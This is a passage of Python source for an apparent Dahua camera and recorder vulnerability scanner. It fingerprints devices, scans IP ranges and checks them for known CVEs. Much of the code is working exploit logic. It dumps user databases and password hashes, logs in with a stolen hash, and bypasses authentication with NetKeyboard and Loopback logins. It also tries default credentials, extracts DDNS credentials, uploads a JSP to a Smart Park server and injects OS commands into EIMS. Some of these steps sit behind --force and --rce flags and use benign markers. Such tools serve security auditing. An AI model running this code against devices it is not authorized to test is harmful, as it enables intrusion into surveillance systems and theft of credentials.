                        realm_data['realm'], realm_data['random'])
                    break

        # HTTP realm
        for service, https in (('http', False), ('https', True)):
            port = self.pmap[service]
            if open_ports.get(port):
                realm = self.http_realm(port, https)
                if realm:
                    fp['realm'] = fp['realm'] or realm
                    fp['is_dahua'] = True
                    fp['sources']['http{}'.format(port)] = 'realm: {}'.format(realm)
                    break

        # RTSP server banner
        rtsp_port = self.pmap['rtsp']
        if open_ports.get(rtsp_port):
            resp = self.proto.rtsp_request('OPTIONS', port=rtsp_port)
            if resp:
                status_line, headers, _ = resp
                server = headers.get('server')
                if server:
                    fp['sources']['rtsp'] = 'Server: {}'.format(server)
                if status_line.startswith('RTSP'):
                    fp['is_dahua'] = fp['is_dahua'] or 'dahua' in (server or '').lower()

        # ONVIF device information (works unauthenticated on many firmwares)
        for service in ('onvif', 'http'):
            port = self.pmap[service]
            if not open_ports.get(port):
                continue
            https = service == 'https'
            onvif = self.proto.onvif_call(
                DahuaProto.ONVIF_GET_DEVICE_INFO, service='device', port=port, https=https)
            if onvif is None:
                continue
            status, body = onvif
            if status == 200 and body and 's:Body' in body:
                for field in ('SerialNumber', 'Model', 'FirmwareVersion'):
                    match = re.search('<{}>([^<]+)</{}>'.format(field, field), body)
                    if match:
                        key = {'SerialNumber': 'serial', 'Model': 'model',
                               'FirmwareVersion': 'firmware'}[field]
                        fp[key] = match.group(1)
                fp['sources']['onvif{}'.format(port)] = 'GetDeviceInformation OK'
                break

        if fp['realm']:
            fp['device_type'] = fp['realm']
        return fp


# ---------------------------------------------------------------- VulnScanner
class VulnScanner:
    """Run all vulnerability checks against a single host."""

    def __init__(self, host, timeout=5.0, force=False, auth=None, threads=32, port_map=None,
                 rce=False):
        self.host = host
        self.timeout = timeout
        self.force = force
        self.auth = auth  # 'user:pass' or None
        self.rce = rce    # enable benign RCE verification (Smart Park JSP, EIMS delay check)
        self.proto = DahuaProto(host, timeout)
        self.findings = []
        self.fingerprint = None
        self.pmap = dict(SERVICE_PORTS)
        if port_map:
            self.pmap.update(port_map)

    # -- findings ------------------------------------------------------
    def add_finding(self, cve_key, evidence='', extra=None):
        entry = next((c for c in CVE_DB if c['cve'] == cve_key), None)
        if not entry:
            return
        finding = {
            'cve': entry['cve'],
            'title': entry['title'],
            'severity': entry['severity'],
            'cvss': entry['cvss'],
            'evidence': evidence,
            'affected': entry['affected'],
            'remediation': entry['remediation'],
            'ref': entry['ref'],
        }
        if extra:
            finding.update(extra)
        self.findings.append(finding)

    def run(self, open_ports=None):
        """Execute every check; returns (fingerprint, findings)."""
        fp = DahuaFingerprint(self.host, self.timeout, port_map=self.pmap)
        if open_ports is None:
            log_head('Port scan {}'.format(self.host))
            open_ports = fp.port_scan(threads=32)
            for port, state in sorted(open_ports.items()):
                if state:
                    log_ok('{}:{} {}{}{}'.format(
                        self.host, port, GREEN, PORT_NAMES.get(port, 'unknown'), RESET))
        self.fingerprint = fp.collect(open_ports)
        self.open_ports = open_ports

        checks = [
            self.check_2017_backdoor,
            self.check_cve_2013_6117,
            self.check_cve_2021_33044,
            self.check_cve_2021_33045,
            self.check_rtsp,
            self.check_onvif,
            self.check_default_creds,
            self.check_debug_services,
            self.check_cve_2021_33046,
            self.check_version_based_cves,
            self.check_platform_smartpark,
            self.check_platform_eims,
        ]
        for check in checks:
            try:
                check()
            except (socket.timeout, OSError) as exc:
                log_warn('{}: {}'.format(check.__name__, exc))
        return self.fingerprint, self.findings

    # -- checks -------------------------------------------------------
    def check_2017_backdoor(self):
        """CVE-2017-3223/7921/7927: /current_config/passwd + /current_config/Account1."""
        for service, https in (('http', False), ('https', True)):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            for path, gen in (('/current_config/passwd', 2), ('/current_config/Account1', 3)):
                resp = self.proto.http_get(path, port=port, https=https)
                if not resp:
                    continue
                status, headers, body = resp
                if status != 200 or not body:
                    continue
                users = self._parse_userdb(body)
                if users:
                    evidence = 'HTTP {0} {1} (Gen{2}): {3} account(s) exposed: {4}'.format(
                        port, path, gen, len(users), ', '.join(u['username'] for u in users))
                    self.add_finding(
                        'CVE-2017-3223 / CVE-2017-7921 / CVE-2017-7927',
                        evidence=evidence, extra={'users': users})
                    if gen == 2:
                        # the Gen2 passwd file stores weak unsalted Gen1 hashes (CVE-2017-7925)
                        self._report_7925(users)
                    if self.force:
                        self._verify_2017_login(port, https, users)

    @staticmethod
    def _parse_userdb(body):
        """Parse the Gen2 (passwd) and Gen3 (Account1) user database formats."""
        users = []
        text = body.decode('latin-1', errors='replace')
        # Gen3: JSON {"<table>": [{"Name": .., "Password": .., "Group": ..}]}
        if text.lstrip().startswith('{'):
            try:
                data = json.loads(text)
                for _key, entries in data.items():
                    if isinstance(entries, list):
                        for entry in entries:
                            if isinstance(entry, dict) and entry.get('Name'):
                                users.append({
                                    'username': entry.get('Name'),
                                    'group': entry.get('Group', ''),
                                    'hash': entry.get('Password', ''),
                                })
                if users:
                    return users
            except ValueError:
                pass
        # Gen2: colon separated lines: id:user:hash:group:...
        for line in text.splitlines():
            if not line or line.startswith('#'):
                continue
            fields = line.split(':')
            if len(fields) >= 4 and fields[1]:
                try:
                    is_admin = fields[3] == '1'
                except IndexError:
                    is_admin = False
                users.append({
                    'username': fields[1],
                    'group': 'admin' if is_admin else fields[3] if len(fields) > 3 else '',
                    'hash': fields[2],
                })
        # sanity: a real user db has at least one line with a plausible name
        users = [u for u in users if re.match(r'^[\w.\-]{2,32}$', u.get('username', ''))]
        return users

    def _verify_2017_login(self, port, https, users):
        """Optionally verify the pass-the-hash login (only with --force)."""
        admin = next((u for u in users if u.get('group') == 'admin'), None)
        if not admin:
            return
        log_warn('Verifying pass-the-hash login with account "{}" (--force)'.format(
            admin['username']))
        reply = self.proto.http_rpc2_login(
            {
                'userName': admin['username'],
                'password': admin['hash'],
                'clientType': 'Web3.0',
                'authorityType': 'OldDigest',
            },
            port=port, https=https)
        if reply and reply.get('result'):
            for finding in self.findings:
                if finding['cve'].startswith('CVE-2017'):
                    finding['evidence'] += ' | CONFIRMED: pass-the-hash login succeeded'
            log_ok('Pass-the-hash login CONFIRMED (admin access)')

    def check_cve_2021_33044(self):
        """CVE-2021-33044: NetKeyboard clientType bypass."""
        # raw DHIP on 5000
        dhip_port = self.pmap['dhip']
        if self.open_ports.get(dhip_port):
            result = self.proto.dhip_netkeyboard_bypass(dhip_port)
            if result and result.get('vulnerable'):
                self.add_finding(
                    'CVE-2021-33044',
                    'DHIP TCP/{}: global.login with clientType="NetKeyboard" returned result=true '
                    '(session {} granted without credentials)'.format(
                        dhip_port, result['reply'].get('session')))
                return
        # HTTP /RPC2_Login variant
        for service, https in (('http', False), ('https', True)):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            reply = self.proto.http_rpc2_login(
                {
                    'userName': 'admin',
                    'loginType': 'Direct',
                    'clientType': 'NetKeyboard',
                    'authorityType': 'Default',
                    'passwordType': 'Default',
                    'password': 'Not Used',
                },
                port=port, https=https)
            if reply and reply.get('result'):
                self.add_finding(
                    'CVE-2021-33044',
                    'HTTP {0} /RPC2_Login: clientType="NetKeyboard" returned result=true '
                    '(session {1} granted without credentials)'.format(
                        port, reply.get('session')))
                return

    def check_cve_2021_33045(self):
        """CVE-2021-33045: Loopback logon bypass (DHIP only)."""
        dhip_port = self.pmap['dhip']
        if not self.open_ports.get(dhip_port):
            return
        result = self.proto.dhip_loopback_bypass(dhip_port)
        if result and result.get('vulnerable'):
            self.add_finding(
                'CVE-2021-33045',
                'DHIP TCP/{}: global.login with ipAddr=127.0.0.1, loginType=Loopback, '
                'clientType=Local returned result=true (session {} granted)'.format(
                    dhip_port, result['reply'].get('session')))

    def check_cve_2021_33046(self):
        """CVE-2021-33046: password reset access control (version-based detection)."""
        build = self._get_build_date()
        if not build:
            return
        if datetime(2017, 1, 1).date() <= build <= datetime(2021, 7, 31).date():
            self.add_finding(
                'CVE-2021-33046',
                'Firmware build date {} falls inside the affected range '
                '(2017-01 .. 2021-07)'.format(build))

    def _fetch_build_date(self, username, password):
        """Login via DHIP and call magicBox.getProductDefinition."""
        try:
            sock = self.proto._tcp_connect(self.pmap['dhip'])
        except OSError:
            return None
        try:
            first = self.proto.dhip_global_login_first(sock, username)
            if not first:
                return None
            hash_ = dahua_gen2_md5_hash(username, password, first['realm'], first['random'])
            login_query = {
                'id': 10001,
                'method': 'global.login',
                'session': first['session'],
                'params': {
                    'userName': username,
                    'password': hash_,
                    'clientType': 'Web3.0',
                    'loginType': 'Direct',
                    'authorityType': 'Default',
                },
            }
            reply = self.proto.dhip_call(sock, login_query, call_id=10001)
            if not reply or not reply.get('result'):
                return None
            query = {
                'id': 10002,
                'method': 'magicBox.getProductDefinition',
                'params': None,
                'session': first['session'],
            }
            reply = self.proto.dhip_call(sock, query, call_id=10002)
            if reply and reply.get('result'):
                definition = reply.get('params', {}).get('definition', {})
                build = definition.get('BuildDateTime')
                if build:
                    self.fingerprint['model'] = self.fingerprint['model'] or definition.get('Device')
                    self.fingerprint['firmware'] = self.fingerprint['firmware'] or build
                    return build
            return None
        finally:
            sock.close()

    def check_rtsp(self):
        """RTSP: unauthenticated DESCRIBE and default credentials."""
        rtsp_port = self.pmap['rtsp']
        if not self.open_ports.get(rtsp_port):
            return
        resp = self.proto.rtsp_request('DESCRIBE', '/', rtsp_port)
        if resp:
            status_line, headers, _ = resp
            if status_line.split(' ')[1:2] == ['200']:
                self.add_finding(
                    'RTSP-UNAUTH',
                    'rtsp://{}:{}/ DESCRIBE without credentials returned 200 OK - '
                    'video stream is exposed'.format(self.host, rtsp_port))
                return
        # default credentials on RTSP
        for user, pw in DEFAULT_CREDS[:4]:
            resp = self.proto.rtsp_request(
                'DESCRIBE', '/', rtsp_port, auth='{}:{}'.format(user, pw))
            if resp and resp[0].split(' ')[1:2] == ['200']:
                self.add_finding(
                    'RTSP-DEFAULT-CRED',
                    'RTSP stream accessible with default credentials {}:{} '
                    '(rtsp://{}:{}/)'.format(user, pw, self.host, rtsp_port))
                return

    def check_onvif(self):
        """ONVIF: unauthenticated GetUsers / GetProfiles / GetDeviceInformation."""
        for service in ('onvif', 'http'):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            onvif = self.proto.onvif_call(
                DahuaProto.ONVIF_GET_USERS, service='device', port=port)
            if onvif is None:
                continue
            status, body = onvif
            if status == 200 and body and 'GetUsersResponse' in body:
                names = re.findall(r'<Username>([^<]+)</Username>', body)
                self.add_finding(
                    'ONVIF-UNAUTH',
                    'ONVIF TCP/{0} GetUsers without authentication returned the user list: {1}'.format(
                        port, ', '.join(names) if names else '(parse failed)'))
                return
            onvif = self.proto.onvif_call(
                DahuaProto.ONVIF_GET_PROFILES, service='media', port=port)
            if onvif is None:
                continue
            status, body = onvif
            if status == 200 and body and 'GetProfilesResponse' in body:
                self.add_finding(
                    'ONVIF-UNAUTH',
                    'ONVIF TCP/{} media GetProfiles accessible without authentication '
                    '(stream profiles exposed)'.format(port))
                return

    def check_default_creds(self):
        """Dahua default credentials on DVRIP (with lockout protection)."""
        port = self.open_ports.get(self.pmap['dvrip']) and self.pmap['dvrip'] or \
            (self.pmap['dvrip_alt'] if self.open_ports.get(self.pmap['dvrip_alt']) else None)
        if not port:
            return
        for user, pw in DEFAULT_CREDS:
            result = self.proto.dvrip_login(user, pw, port)
            if result.get('success'):
                self.add_finding(
                    'DEFAULT-CRED',
                    'DVRIP TCP/{} login succeeded with default credentials {}:{}'.format(
                        port, user, pw),
                    extra={'credentials': '{}:{}'.format(user, pw)})
                return
            if result.get('locked'):
                log_warn('Account appears locked - stopping default credential checks')
                return
            tries = result.get('tries_left')
            if tries is not None and tries <= 1:
                log_warn('Only {} login attempt(s) left - stopping to avoid lockout'.format(tries))
                return

    def check_debug_services(self):
        """Debug console (6789) and telnet (23) exposure."""
        if self.open_ports.get(self.pmap['bdconsole']):
            self.add_finding(
                'BD-CONSOLE',
                'TCP/{} (Dahua bdconsole debug service) is reachable from the network'.format(
                    self.pmap['bdconsole']))
        if self.open_ports.get(self.pmap['telnet']):
            self.add_finding(
                'TELNET-OPEN',
                'TCP/{} (telnet) is reachable from the network'.format(self.pmap['telnet']))

    # -- CVE-2017-7925: weak Gen1 hashes inside the exposed passwd file -------
    COMMON_PASSWORDS = ('admin', 'admin123', 'admin1234', 'dahua', 'dahua2020',
                       '888888', '666666', '999999', '123456', '12345678',
                       'password', 'pass1234', '88888888', '111111', 'root',
                       'abc123', 'qwerty', 'guest', 'test', 'system')

    def _report_7925(self, users):
        """The Gen2 passwd file stores weak unsalted 8-char Gen1 hashes."""
        lookup = {dahua_gen1_hash(pw): pw for pw in self.COMMON_PASSWORDS}
        hashed = []
        recovered = []
        for user in users:
            pw_hash = (user.get('hash') or '').strip()
            if not re.match(r'^[A-Za-z0-9]{8}$', pw_hash):
                continue
            hashed.append('{}:{}'.format(user['username'], pw_hash))
            if pw_hash in lookup:
                recovered.append('{}:{}'.format(user['username'], lookup[pw_hash]))
        if not hashed:
            return
        if recovered:
            evidence = ('/current_config/passwd contains weak unsalted Gen1 hashes; dictionary '
                        'check recovered: {} (remaining hashes are offline-crackable: {})'
                        .format(', '.join(recovered), ', '.join(hashed)))
        else:
            evidence = ('/current_config/passwd contains weak unsalted Gen1 hashes: {} '
                        '(offline-crackable, no dictionary match)'.format(', '.join(hashed)))
        self.add_finding('CVE-2017-7925', evidence=evidence,
                         extra={'recovered': recovered, 'hashes': hashed})

    # -- CVE-2013-6117: legacy unauthenticated DVRIP config commands ----------
    def check_cve_2013_6117(self):
        """CVE-2013-6117: legacy DVRs answer config commands without any login."""
        for service in ('dvrip', 'dvrip_alt'):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            reply = self.proto.dvrip_2013_query(DVRIP_2013_DETECT, port)
            if not reply or reply[:1] != b'\xb1':
                continue
            version = self._2013_string(DVRIP_2013_VERSION, port)
            serial = self._2013_string(DVRIP_2013_SERIAL, port)
            entries, users = self._2013_users(port)
            ddns = self._2013_ddns(port)
            evidence = ('DVRIP TCP/{}: legacy config commands answered WITHOUT any login '
                        '(authentication bypass)'.format(port))
            if version:
                evidence += '; version={}'.format(version)
            if serial:
                evidence += '; serial={}'.format(serial)
            if entries:
                evidence += '; accounts + password hashes disclosed: {}'.format(', '.join(entries))
            if ddns:
                evidence += '; DDNS credentials disclosed: {}'.format(ddns)
            self.add_finding('CVE-2013-6117', evidence=evidence, extra={'users': users})
            return

    def _2013_string(self, packet, port):
        reply = self.proto.dvrip_2013_query(packet, port)
        if not reply:
            return None
        match = re.search(rb'\x00{8,}([\x20-\x7e]{4,})', reply)
        return match.group(1).decode('latin-1') if match else None

    def _2013_users(self, port):
        """Parse the legacy user database reply (entries: id:name:hash:group:...)."""
        reply = self.proto.dvrip_2013_query(DVRIP_2013_USERS, port)
        if not reply:
            return None, None
        entries = []
        users = []
        for chunk in reply.split(b'&&'):
            match = re.search(rb'(\d+):([\w.\-]{2,32}):([A-Za-z0-9]{8})(?::(\d+))?', chunk)
            if not match:
                continue
            name = match.group(2).decode('latin-1')
            pw_hash = match.group(3).decode('latin-1')
            group = 'admin' if match.group(4) == b'1' else (
                match.group(4).decode('latin-1') if match.group(4) else 'user')
            entries.append('{}({})'.format(name, pw_hash))
            users.append({'username': name, 'hash': pw_hash, 'group': group})
        return entries or None, users or None

    def _2013_ddns(self, port):
        """Parse DDNS credentials out of the legacy DDNS config reply."""
        reply = self.proto.dvrip_2013_query(DVRIP_2013_DDNS, port)
        if not reply:
            return None
        match = re.search(rb'&&(?:G4-IP|NO-IP|Dyndns) DDNS&&(.*)', reply, re.DOTALL)
        if not match:
            return None

        def clean(part):
            return re.sub(rb'[^\x20-\x7e]', b'', part).decode('latin-1')

        parts = match.group(1).split(b'&&')
        if len(parts) < 5 or not clean(parts[3]):
            return None
        return '{}:{}@{}:{}'.format(clean(parts[3]), clean(parts[4]),
                                    clean(parts[0]), clean(parts[1]))

    # -- version-based CVEs (Dahua PSIRT advisories) ---------------------------
    VERSION_CVES = [
        # (cve, affected series tags, firmware build cutoff, short note)
        ('CVE-2025-31700',
         {'ipc-1xxx', 'ipc-2xxx', 'ipc-wx', 'ipc-ecxx', 'sd3a', 'sd2a', 'sd3d', 'sdt2a', 'sd2c'},
         date(2025, 4, 16), 'buffer overflow via crafted packets (crash / potential RCE)'),
        ('CVE-2025-31701',
         {'ipc-1xxx', 'ipc-2xxx', 'ipc-wx', 'ipc-ecxx', 'sd3a', 'sd2a', 'sd3d', 'sdt2a', 'sd2c'},
         date(2025, 4, 16), 'buffer overflow via crafted packets (crash / potential RCE)'),
        ('CVE-2025-31702',
         {'ipc-1xxx', 'ipc-2xxx', 'ipc-wx', 'ipc-ecxx', 'sd3a', 'sd2a', 'sd3d', 'sdt2a', 'sd2c',
          'tpc-aebf5201', 'tpc-ca'},
         date(2025, 7, 1), 'admin password tampering -> privilege escalation'),
        ('CVE-2026-29114', {'ipc'}, date(2026, 4, 15), 'device CA root certificate exposure'),
        ('CVE-2026-29115', {'ipc', 'sd'}, date(2026, 3, 26), 'authenticated remote DoS (reboot)'),
        ('CVE-2026-29116',
         {'ipc', 'sd', 'nvr', 'xvr', 'evs', 'vto', 'vth', 'asi', 'tpc'},
         date(2026, 3, 26), 'unauthenticated remote DoS (reboot)'),
    ]

    def _get_build_date(self):
        """Firmware build date via authenticated magicBox query or the ONVIF string. Cached."""
        if getattr(self, '_build_date', None) is not None or getattr(self, '_build_date_failed', False):
            return self._build_date
        build_date = None
        dhip_port = self.pmap['dhip']
        # try authenticated product definition if credentials were supplied
        if self.auth and self.open_ports.get(dhip_port):
            username, _, password = self.auth.partition(':')
            session = self.proto.dhip_login(username, password, dhip_port)
            if session:
                log_ok('Authenticated login OK - fetching firmware build date')
                build_date = self._fetch_build_date(username, password)
        if build_date is None and self.fingerprint.get('firmware'):
            # ONVIF FirmwareVersion, e.g. "2.620.0000006.4.R, Build: 2020-06-23"
            match = re.search(r'[Bb]uild[: ]+(\d{4}-\d{2}-\d{2})', self.fingerprint['firmware'])
            if match:
                build_date = match.group(1)
        self._build_date = None
        if build_date:
            try:
                self._build_date = datetime.strptime(build_date, '%Y-%m-%d').date()
            except ValueError:
                pass
        self._build_date_failed = self._build_date is None
        return self._build_date

    @staticmethod
    def _model_series_tags(model):
        """Map a Dahua model string (e.g. 'IPC-HDBW23A0RN-ZS') to advisory series tags."""
        tags = set()
        if not model:
            return tags
        model = model.upper()
        family = re.match(r'^(IPC|SD|NVR|XVR|EVS|VTO|VTH|ASI|TPC)', model)
        if not family:
            return tags
        tags.add(family.group(1).lower())
        if family.group(1) == 'IPC':
            series = re.match(r'^IPC-([A-Z]+)(\d)', model)
            if series:
                tags.add('ipc-{}xxx'.format(series.group(2)))
            if model.startswith('IPC-EC'):
                tags.add('ipc-ecxx')
            if re.match(r'^IPC-W[A-Z]?\d', model):
                tags.add('ipc-wx')
        elif family.group(1) == 'SD':
            for series in ('SD3A', 'SD2A', 'SD3D', 'SDT2A', 'SD2C'):
                if model.startswith(series):
                    tags.add(series.lower())
        elif family.group(1) == 'TPC':
            if model.startswith('TPC-AEBF5201'):
                tags.add('tpc-aebf5201')
            elif model.startswith('TPC-CA'):
                tags.add('tpc-ca')
        return tags

    def check_version_based_cves(self):
        """Version-based detection for the 2025/2026 Dahua PSIRT advisories."""
        model = self.fingerprint.get('model') or ''
        tags = self._model_series_tags(model)
        if not tags:
            return
        build = self._get_build_date()
        if not build:
            return
        for cve, families, cutoff, note in self.VERSION_CVES:
            if not (tags & families) or build >= cutoff:
                continue
            evidence = ('Model "{}" belongs to a series named in the vendor advisory and the '
                        'firmware build date ({}) predates the fixed builds ({}): {} - potentially '
                        'affected, confirm against the Dahua PSIRT affected-model list'
                        .format(model, build, cutoff, note))
            if cve in ('CVE-2026-29115', 'CVE-2026-29116'):
                evidence += (' (version-based detection only: active DoS verification is '
                             'intentionally not implemented because it would crash the device)')
            self.add_finding(cve, evidence=evidence,
                             extra={'model': model, 'build_date': str(build)})

    # -- Dahua server platforms (Smart Park / EIMS) ----------------------------
    SMARTPARK_ENDPOINTS = (
        # (upload endpoint, file form field, extra form fields, readback URL prefix)
        ('/emap/devicePoint_addImgIco?hasSubsystem=true', 'upload', (),
         '/upload/emap/society_new/'),
        ('/publishing/publishing/material/file/video', 'Filedata',
         (('poc', 'poc'), ('Submit', 'submit')), '/publishingImg/'),
    )

    def check_platform_smartpark(self):
        """CVE-2023-3836: unrestricted file upload on the Smart Park platform (server)."""
        for service, https in (('http', False), ('https', True)):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            marker = 'dhc{}'.format(os.urandom(5).hex())
            for endpoint, field, fields, prefix in self.SMARTPARK_ENDPOINTS:
                self._smartpark_upload(endpoint, field, list(fields), prefix, port, https, marker)

    def _smartpark_upload(self, endpoint, field, extra_fields, readback_prefix, port, https,
                          marker):
        """Prove one Smart Park upload endpoint: benign .txt proof (+ .jsp RCE with --rce)."""
        resp = self.proto.http_post_multipart(
            endpoint, files=[(field, marker + '.txt',
                             'DahuaConsole benign upload check {}'.format(marker))],
            fields=extra_fields, port=port, https=https)
        path = self._smartpark_uploaded_path(resp)
        if not path:
            return False
        readback = self.proto.http_get(readback_prefix + path, port=port, https=https)
        if not (readback and readback[0] == 200 and marker.encode('latin-1') in readback[2]):
            return False
        evidence = ('Smart Park platform: {} accepted a .txt upload (unrestricted file type) '
                    'and the file is readable at {}{} - remove the uploaded file'
                    .format(endpoint, readback_prefix, path))
        self.add_finding('CVE-2023-3836', evidence=evidence,
                         extra={'platform': 'Smart Park',
                                'uploaded_file': readback_prefix + path})
        if self.rce:
            jsp = '<%out.println("{}");%>'.format(marker)
            resp = self.proto.http_post_multipart(
                endpoint, files=[(field, marker + '.jsp', jsp)],
                fields=extra_fields, port=port, https=https)
            jpath = self._smartpark_uploaded_path(resp)
            if jpath:
                readback = self.proto.http_get(readback_prefix + jpath, port=port, https=https)
                if readback and readback[0] == 200 and marker.encode('latin-1') in readback[2]:
                    self.findings[-1]['evidence'] += (' | RCE CONFIRMED: benign JSP marker '
                                                     'executed ({}{} - remove this file)'
                                                     .format(readback_prefix, jpath))
                    self.findings[-1]['rce_confirmed'] = True
                    log_ok('CVE-2023-3836: RCE confirmed (benign JSP marker executed)')
        return True

    @staticmethod
    def _smartpark_uploaded_path(resp):
        """Parse the two upload JSON replies: {"code":1,"data":path} / {"data":{"path":...}}."""
        if not resp or resp[0] != 200 or not resp[2]:
            return None
        try:
            data = json.loads(resp[2].decode('utf-8', errors='replace'))
        except ValueError:
            return None
        if isinstance(data.get('data'), dict):
            return data['data'].get('path')
        if data.get('code') in (1, '1') and data.get('data'):
            return data['data']
        return None

    # -- EIMS command injection -------------------------------------------------
    EIMS_CAPTURE_PATH = '/config/asst/system_setPassWordValidate.action/capture_handle.action'

    def check_platform_eims(self):
        """CVE-2024-13985: EIMS capture_handle.action command injection (RCE, server)."""
        for service, https in (('http', False), ('https', True)):
            port = self.pmap[service]
            if not self.open_ports.get(port):
                continue
            reach = self.proto.http_get(self.EIMS_CAPTURE_PATH + '?captureFlag=true',
                                        port=port, https=https)
            if not reach or reach[0] == 404:
                continue
            # the EIMS capture handler answered - this path only exists on EIMS servers
            if not self.rce:
                log_info('capture_handle.action reachable on {}:{} (EIMS endpoint of '
                         'CVE-2024-13985) - run with --rce to confirm (time-based check)'
                         .format(self.host, port))
                continue
            start = time.time()
            self.proto.http_get(self.EIMS_CAPTURE_PATH + '?captureFlag=true',
                                port=port, https=https)
            baseline = time.time() - start
            confirmed = None
            for command in ('ping%20-c%204%20127.0.0.1', 'ping%20-n%204%20127.0.0.1'):
                start = time.time()
                self.proto.http_get(
                    self.EIMS_CAPTURE_PATH + '?captureFlag=true&captureCommand=' + command,
                    port=port, https=https)
                delay = time.time() - start
                if delay - baseline > 2.5:
                    confirmed = (command.replace('%20', ' '), baseline, delay)
                    break
            if confirmed:
                command, baseline, delay = confirmed
                self.add_finding(
                    'CVE-2024-13985',
                    'EIMS capture_handle.action executed the injected command "{}" - response '
                    'took {:.1f}s vs {:.1f}s baseline (blind OS command injection confirmed)'
                    .format(command, delay, baseline),
                    extra={'platform': 'EIMS', 'rce_confirmed': True})
            else:
                log_warn('capture_handle.action reachable on {}:{} but no command delay '
                         'observed (patched, async handler, or not vulnerable)'.format(
                             self.host, port))


# ---------------------------------------------------------------- NetScanner
class NetScanner:
    """Threaded CIDR / IP-range scanner that discovers Dahua devices."""

    def __init__(self, targets, ports=None, threads=32, timeout=2.0):
        self.targets = targets  # raw string: CIDR / range / single / comma list
        self.ports = ports or DEFAULT_PORTS
        self.threads = threads
        self.timeout = timeout

    def parse_targets(self):
        """Parse '192.168.1.0/24', '10.0.0.1-10.0.0.5', 'IP' or comma lists."""
        ips = []
        for part in re.split(r'[,\s]+', self.targets.strip()):
            if not part:
                continue
            if '-' in part and not part.startswith('-'):
                start, end = part.split('-', 1)
                start_ip = ipaddress.ip_address(start.strip())
                end_ip = ipaddress.ip_address(end.strip())
                if start_ip.version != end_ip.version:
                    raise ValueError('range version mismatch: {}'.format(part))
                current = int(start_ip)
                end_int = int(end_ip)
                while current <= end_int:
                    ips.append(str(ipaddress.ip_address(current)))
                    current += 1
            elif '/' in part:
                network = ipaddress.ip_network(part, strict=False)
                if network.num_addresses > 65536:
                    raise ValueError('network too large: {} (max 65536 addresses)'.format(part))
                ips.extend(host.exploded for host in network.hosts()) \
                    if network.num_addresses > 2 else ips.append(str(network.network_address))
            else:
                ips.append(str(ipaddress.ip_address(part)))
        return ips

    def _probe_host(self, ip):
        open_ports = {}
        for port in self.ports:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(self.timeout)
                sock.connect((ip, port))
                sock.close()
                open_ports[port] = True
            except OSError:
                continue
        if not open_ports:
            return None
        fp = DahuaFingerprint(ip, self.timeout).collect(open_ports)
        return fp

    def scan(self):
        """Scan all targets; returns list of device fingerprints (only hosts with open ports)."""
        ips = self.parse_targets()
        log_head('Network scan: {} address(es), {} threads'.format(len(ips), self.threads))
        devices = []
        with ThreadPoolExecutor(max_workers=self.threads) as pool:
            futures = {pool.submit(self._probe_host, ip): ip for ip in ips}
            done = 0
            for future in as_completed(futures):
                ip = futures[future]
                done += 1
                try:
                    fp = future.result()
                except Exception:
                    fp = None
                if fp:
                    tag = '{}[DAHUA]{}'.format(GREEN, RESET) if fp.get('is_dahua') else \
                        '{}[other]{}'.format(YELLOW, RESET)
                    print('  {0:16} {1} ports: {2}'.format(
                        ip, tag, ','.join(str(p) for p in fp['open_ports'])))
                    if fp.get('is_dahua'):
                        devices.append(fp)
                if done % 64 == 0:
                    log_info('progress: {}/{}'.format(done, len(ips)))
        log_info('Scan finished: {} host(s) with open ports, {} Dahua device(s)'.format(
            done, len(devices)))
        return devices


# ---------------------------------------------------------------- Report
class Report:
    """Console + JSON reporting."""

    WIDTH = 78

    @staticmethod
    def print_fingerprint(fp):
        print('\n{}{}+ Device fingerprint: {}{}'.format(BOLD, CYAN, fp.get('host'), RESET))
        rows = [
            ('Device type / realm', fp.get('device_type') or '(unknown)'),
            ('Model (ONVIF)', fp.get('model') or '(unknown)'),
            ('Serial (ONVIF)', fp.get('serial') or '(unknown)'),
            ('Firmware', fp.get('firmware') or '(unknown)'),
            ('Dahua device', 'yes' if fp.get('is_dahua') else 'no / not confirmed'),
        ]
        for label, value in rows:
            print('  {0:22} {1}'.format(label + ':', value))
        if fp.get('open_ports'):
            print('  Open ports:          {}'.format(', '.join(
                '{} ({})'.format(p, s) for p, s in fp['open_ports'].items())))

    @classmethod
    def print_findings(cls, findings, host):
        print('\n{}{}+ Findings: {}{}'.format(BOLD, RED, host, RESET))
        if not findings:
            print('  {}No publicly known Dahua vulnerabilities detected.{}'.format(GREEN, RESET))
            return
        for finding in findings:
            color = SEVERITY_COLOR.get(finding['severity'], WHITE)
            print('  {}[{}]{} {} {}'.format(
                color, finding['severity'].upper(), RESET, finding['cve'], finding['title']))
            print('    Evidence  : {}'.format(finding.get('evidence', '-')))
            print('    CVSS      : {}   Affected: {}'.format(
                finding.get('cvss'), finding.get('affected', '-')))
            print('    Fix       : {}'.format(finding.get('remediation', '-')))
            if finding.get('ref'):
                print('    Reference : {}'.format(finding['ref']))
            if finding.get('users'):
                print('    Users     : {}'.format(', '.join(
                    '{}({})'.format(u['username'], u['group']) for u in finding['users'])))
            print()

    @staticmethod
    def summary(findings):
        counts = {}
        for finding in findings:
            counts[finding['severity']] = counts.get(finding['severity'], 0) + 1
        return counts

    @classmethod
    def print_summary(cls, all_findings):
        counts = cls.summary(all_findings)
        total = sum(counts.values())
        print('{}{}+ Summary{}: {} finding(s)  {}Critical{}  {}High{}  {}Medium{}  {}Low{}  {}Info{}'.format(
            BOLD, CYAN, RESET, total,
            RED, RESET, MAGENTA, RESET, YELLOW, RESET, CYAN, RESET, GREEN, RESET))
        for severity in ('Critical', 'High', 'Medium', 'Low', 'Info'):
            if counts.get(severity):
                print('  {}: {}'.format(severity, counts[severity]))

    @staticmethod
    def to_json(target, fp, findings, scan_only=False):
        return {
            'target': target,
            'scan_date': datetime.now(timezone.utc).isoformat(),
            'tool': 'DahuaConsole-Enhanced/{}'.format(__version__),
            'fingerprint': fp,
            'scan_only': scan_only,
            'findings': findings,
            'summary': Report.summary(findings),
        }

    @staticmethod
    def save_json(report, path):
        with open(path, 'w', encoding='utf-8') as handle:
            json.dump(report, handle, indent=2, ensure_ascii=False)
        log_ok('JSON report saved: {}'.format(path))


# ---------------------------------------------------------------- Standalone CLI
def standalone_main():
    banner = '[Dahua Vulnerability Scanner {} - for DahuaConsole (Enhanced)]'.format(__version__)
